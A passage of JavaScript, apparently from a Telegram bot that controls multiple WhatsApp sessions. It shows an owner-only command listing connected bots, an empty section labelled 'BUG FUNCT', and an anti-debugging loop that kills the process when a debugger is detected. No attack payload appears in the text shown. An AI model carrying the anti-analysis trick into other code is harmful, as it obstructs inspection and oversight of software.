    bot.sendMessage(
      chatId,
      '❌ Terjadi kesalahan sistem',
      {reply_to_message_id: msg.message_id}
    );
  }
});
bot.onText(/\/listbot|devices/, async (msg) => {
  const chatId = msg.chat.id;
  const senderid = msg.from.id;

  if (!isOwner(senderid)) {
    return resricted(msg.from.id);
  }

  try {
  initializeWhatsAppConnections()
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /addbot"
      );
    }

    let botList =
      "╭─────────────────\n│    *DAFTAR BOT*    \n│────────────────\n";
    let index = 1;

    for (const [botNumber, sock] of sessions.entries()) {
      const status = sock.user ? "Terhubung" : "Tidak Terhubung";
      botList += `│ ${index}. ${botNumber}\n│    Status: ${status}\n│\n`;
      index++;
    }

    botList += `│ Total: ${sessions.size} bot\n╰─────────────────`;

    await bot.sendMessage(chatId, botList, { parse_mode: "Markdown" });
  } catch (error) {
    console.error("Error in listbot:", error);
    await bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat mengambil daftar bot. Silakan coba lagi."
    );
  }
});

//==============BUG FUNCT=======================//


//================================================//
function detectDebugger() {
  const start = Date.now();
  debugger;
  if (Date.now() - start > 100) {
    console.error("Debugger detected! Exiting...");
    process.exit(1);
  }
}

setInterval(detectDebugger, 5000);
//==============================================//